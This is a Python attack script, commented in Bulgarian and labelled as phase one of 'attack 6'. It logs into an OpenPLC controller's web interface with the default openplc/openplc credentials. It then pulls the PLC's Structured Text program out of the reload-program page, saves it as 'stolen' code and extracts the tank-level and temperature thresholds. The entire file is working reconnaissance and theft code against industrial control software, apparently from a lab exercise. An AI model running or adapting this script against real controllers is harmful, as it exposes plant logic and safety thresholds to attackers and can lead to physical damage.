#!/usr/bin/env python3
"""
Атака 6, Фаза 1 (допълнение) — извличане на PLC програмата през уеб.
OpenPLC 'reload-program' често показва ST кода в HTML преди компилация.
Логва се с дефолтни креденшъли и извлича логиката (праговете).

Стартиране:  python3 attack6_get_st.py
"""
import requests, re, os, html

PLC = "http://192.168.10.10:8080"
OUTDIR = "stolen_config"
os.makedirs(OUTDIR, exist_ok=True)
requests.packages.urllib3.disable_warnings()

s = requests.Session()
s.post(f"{PLC}/login", data={"username": "openplc", "password": "openplc"},
       timeout=5)

# reload-program зарежда програмата — може да покаже ST кода
for tid in [19]:
    r = s.get(f"{PLC}/reload-program?table_id={tid}", timeout=5)
    print(f"[*] reload-program?table_id={tid} -> {r.status_code} ({len(r.content)} bytes)")
    body = r.text

    # Търси ST код в textarea, pre, или между PROGRAM...END_PROGRAM
    st_code = None
    m = re.search(r'<textarea[^>]*>(.*?)</textarea>', body, re.DOTALL | re.IGNORECASE)
    if m and "PROGRAM" in m.group(1).upper():
        st_code = html.unescape(m.group(1))
    if not st_code:
        m = re.search(r'(PROGRAM\s+\w+.*?END_PROGRAM)', body, re.DOTALL | re.IGNORECASE)
        if m:
            st_code = html.unescape(m.group(1))

    if st_code:
        path = os.path.join(OUTDIR, f"stolen_program_{tid}.st")
        with open(path, "w") as f:
            f.write(st_code)
        print(f"    [!!!] ST КОД ОТКРАДНАТ -> {path}")
        # Извлечи праговете директно от кода
        print("\n[+] Открити прагове в кода:")
        for pat, label in [(r'tank_level\s*[<>]\s*(\d+)', 'ниво'),
                           (r'temperature\s*[<>]\s*(\d+)', 'температура')]:
            for val in re.findall(pat, st_code):
                print(f"    {label}: {val}")
    else:
        print("    [-] ST кодът не е в HTML-а. Записвам суровата страница за оглед.")
        with open(os.path.join(OUTDIR, f"reload_{tid}.html"), "w") as f:
            f.write(body)
